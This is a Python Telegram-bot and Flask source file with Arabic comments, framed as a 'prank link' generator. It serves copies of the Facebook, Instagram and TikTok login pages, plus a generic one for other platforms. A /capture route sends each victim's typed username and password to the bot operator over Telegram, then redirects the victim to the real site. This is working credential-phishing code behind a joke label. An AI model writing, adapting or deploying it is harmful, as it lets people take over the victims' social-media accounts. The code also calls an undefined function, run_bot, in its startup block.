import os
import json
import base64
import threading
from datetime import datetime
from flask import Flask, request, render_template_string, redirect
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "ضع_التوكن_هنا")
bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

PLATFORMS = {
    "facebook":  {"name": "فيسبوك",   "color": "#1877f2", "bg": "#f0f2f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg", "real_url": "https://m.facebook.com"},
    "instagram": {"name": "إنستغرام", "color": "#0095f6", "bg": "#fafafa", "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg", "real_url": "https://www.instagram.com"},
    "snapchat":  {"name": "سناب شات", "color": "#fffc00", "bg": "#fffc00", "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg", "real_url": "https://web.snapchat.com"},
    "telegram":  {"name": "تيليجرام", "color": "#0088cc", "bg": "#f5f5f5", "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg", "real_url": "https://web.telegram.org"},
    "tiktok":    {"name": "تيك توك",  "color": "#fe2c55", "bg": "#000000", "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg", "real_url": "https://www.tiktok.com"},
    "twitter":   {"name": "تويتر",    "color": "#1da1f2", "bg": "#ffffff", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg", "real_url": "https://twitter.com"},
    "whatsapp":  {"name": "واتساب",   "color": "#25d366", "bg": "#ece5dd", "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg", "real_url": "https://web.whatsapp.com"},
}

# ================= كود البوت =================
def encode_payload(page, victim, chat_id):
    data = {"page": page, "victim": victim, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try: return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except: return None

@bot.message_handler(commands=["start"])
def start(m):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    for key, info in PLATFORMS.items():
        kb.add(KeyboardButton(info["name"]))
    bot.send_message(m.chat.id,
        "🎭 <b>بوت الروابط المزحة</b>\n\nاختر المنصة من الأزرار تحت 👇\nبعدها اكتب اسم الشخص اللي بتمزح معه.",
        parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: any(p["name"] in m.text for p in PLATFORMS.values()))
def choose_platform(m):
    page = next((k for k, v in PLATFORMS.items() if v["name"] in m.text), None)
    if page:
        msg = bot.send_message(m.chat.id, f"✅ اخترت: <b>{PLATFORMS[page]['name']}</b>\n\n✏️ اكتب الآن <b>اسم الشخص</b>:", parse_mode="HTML")
        bot.register_next_step_handler(msg, ask_victim, page)
    else:
        bot.send_message(m.chat.id, "⚠️ اختر المنصة من الأزرار.")

def ask_victim(m, page):
    victim = m.text.strip()
    if len(victim) > 50:
        bot.send_message(m.chat.id, "⚠️ الاسم طويل جداً")
        return
    
    token = encode_payload(page, victim, m.chat.id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    link = f"{base_url}/p/{page}?t={token}"
    
    text = (f"🎭 <b>تم توليد الرابط!</b>\n\n"
            f"👤 الضحية: <b>{victim}</b>\n"
            f"📱 المنصة: <b>{PLATFORMS[page]['name']}</b>\n\n"
            f"🔗 <code>{link}</code>\n\n"
            f"📋 <b>انسخ الرابط وأرسله لصديقك</b>")
    
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=link))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: True)
def other(m):
    bot.send_message(m.chat.id, "استخدم /start لاختيار منصة 😄")

# ================= تصاميم الصفحات (HTML) =================
def get_page_html(platform, color, bg, logo, token):
    # تصميم فيسبوك
    if platform == "facebook":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Facebook – log in or sign up</title>
        <style>body{{background:#f0f2f5;font-family:Helvetica, Arial, sans-serif;text-align:center;margin:0;padding-top:50px}}
        .logo{{width:240px;margin-bottom:20px}} .box{{background:#fff;padding:20px;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,.1), 0 8px 16px rgba(0,0,0,.1);width:350px;margin:0 auto;box-sizing:border-box}}
        input{{width:100%;padding:14px;margin-bottom:12px;border:1px solid #dddfe2;border-radius:6px;font-size:17px;box-sizing:border-box}}
        button{{width:100%;padding:14px;background:#1877f2;color:#fff;border:none;border-radius:6px;font-size:20px;font-weight:bold;cursor:pointer}}
        .forgot{{color:#1877f2;font-size:14px;text-decoration:none;display:block;margin-top:15px}}
        .msg{{color:red;font-size:14px;margin-bottom:10px;display:none;text-align:center}}</style></head>
        <body><img src="{logo}" class="logo"><div class="box">
        <form method="POST" action="/capture" onsubmit="return checkPwd()">
        <p id="err" class="msg"></p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" placeholder="Email address or phone number" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log In</button></form><a href="#" class="forgot">Forgotten password?</a></div>
        <script>
        function checkPwd() {{
            var p = document.getElementById("pass").value;
            if(p.length < 6) {{
                document.getElementById("err").style.display = "block";
                document.getElementById("err").innerText = "كلمة السر غير صحيحة، يرجى المحاولة مرة أخرى أو تعيين كلمة سر أقوى!";
                return false;
            }}
            return true;
        }}
        </script></body></html>
        """
    # ... (بقية تصاميم إنستقرام وسناب وتيك توك زي ما هي)
    elif platform == "instagram":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>Instagram</title>
        <style>body{{background:#fafafa;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#fff;border:1px solid #dbdbdb;padding:40px;width:350px;text-align:center;box-sizing:border-box}}
        .logo{{width:175px;margin-bottom:35px}} input{{width:100%;padding:10px;margin-bottom:6px;border:1px solid #dbdbdb;border-radius:3px;background:#fafafa;font-size:14px;box-sizing:border-box}}
        button{{width:100%;padding:8px;background:#0095f6;color:#fff;border:none;border-radius:4px;font-weight:bold;margin-top:10px;cursor:pointer}}
        .msg{{color:red;font-size:14px;margin-bottom:10px;display:none}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return checkPwd()">
        <p id="err" class="msg"></p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" placeholder="Phone number, username, or email" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log In</button></form></div>
        <script>
        function checkPwd() {{
            var p = document.getElementById("pass").value;
            if(p.length < 6) {{
                document.getElementById("err").style.display = "block";
                document.getElementById("err").innerText = "كلمة المرور غير صحيحة، يرجى المحاولة مرة أخرى.";
                return false;
            }}
            return true;
        }}
        </script></body></html>
        """
    elif platform == "tiktok":
        return f"""
        <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>TikTok</title>
        <style>body{{background:#000;font-family:Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
        .box{{background:#121212;padding:40px;border-radius:8px;width:340px;text-align:center;border:1px solid #222}}
        .logo{{width:130px;margin-bottom:20px;filter:invert(1)}} input{{width:100%;padding:12px;margin-bottom:10px;border:1px solid #333;border-radius:4px;background:#222;color:#fff;box-sizing:border-box}}
        button{{width:100%;padding:12px;background:#fe2c55;color:#fff;border:none;border-radius:4px;font-weight:bold;font-size:16px;cursor:pointer}}
        .msg{{color:red;font-size:14px;margin-bottom:10px;display:none}}</style></head>
        <body><div class="box"><img src="{logo}" class="logo">
        <form method="POST" action="/capture" onsubmit="return checkPwd()">
        <p id="err" class="msg"></p>
        <input type="hidden" name="t" value="{token}">
        <input type="text" name="user" placeholder="Email or username" required>
        <input type="password" name="pass" id="pass" placeholder="Password" required>
        <button type="submit">Log in</button></form></div>
        <script>
        function checkPwd() {{
            var p = document.getElementById("pass").value;
            if(p.length < 6) {{
                document.getElementById("err").style.display = "block";
                document.getElementById("err").innerText = "كلمة المرور غير صحيحة، يرجى المحاولة مرة أخرى.";
                return false;
            }}
            return true;
        }}
        </script></body></html>
        """
    # تصميم عام للباقي
    return f"""
    <html dir="ltr"><head><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>{platform}</title>
    <style>body{{background:{bg};font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}}
    .box{{background:#fff;padding:40px;border-radius:8px;width:340px;text-align:center;box-shadow:0 4px 15px rgba(0,0,0,.1)}}
    .logo{{width:60px;margin-bottom:20px}} input{{width:100%;padding:14px;margin-bottom:10px;border:1px solid #ccc;border-radius:6px;box-sizing:border-box}}
    button{{width:100%;padding:14px;background:{color};color:#fff;border:none;border-radius:6px;font-weight:bold;font-size:16px;cursor:pointer}}
    .msg{{color:red;font-size:14px;margin-bottom:10px;display:none}}</style></head>
    <body><div class="box"><img src="{logo}" class="logo">
    <form method="POST" action="/capture" onsubmit="return checkPwd()">
    <p id="err" class="msg"></p>
    <input type="hidden" name="t" value="{token}">
    <input type="text" name="user" placeholder="Username or Email" required>
    <input type="password" name="pass" id="pass" placeholder="Password" required>
    <button type="submit">Log In</button></form></div>
    <script>
    function checkPwd() {{
        var p = document.getElementById("pass").value;
        if(p.length < 6) {{
            document.getElementById("err").style.display = "block";
            document.getElementById("err").innerText = "كلمة المرور غير صحيحة، يرجى المحاولة مرة أخرى.";
            return false;
        }}
        return true;
    }}
    </script></body></html>
    """


@app.route("/")
def home():
    return "Bot is running!", 200

@app.route("/p/<platform>")
def show_platform(platform):
    if platform not in PLATFORMS: return "Not Found", 404
    info = PLATFORMS[platform]
    token = request.args.get("t", "")
    return get_page_html(platform, info["color"], info["bg"], info["logo"], token)

@app.route("/capture", methods=["POST"])
def capture():
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    page = data.get("page", "facebook")
    
    msg = (f"🎭 <b>محاولة مزحة جديدة!</b>\n\n👤 الضحية: <b>{data.get('victim','?')}</b>\n📱 المنصة: <b>{page}</b>\n📝 كتب: <code>{user}</code>\n🔑 الباسوورد: <code>{pwd}</code>")
    target = data.get("chat_id")
    if target:
        try: bot.send_message(target, msg, parse_mode="HTML")
        except: pass
    
    # بعد ما يكتب كلمة سر قوية (6 حروف أو أكثر) بيحول للصفحة الحقيقية
    real_url = PLATFORMS.get(page, {}).get("real_url", "https://google.com")
    return redirect(real_url)

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
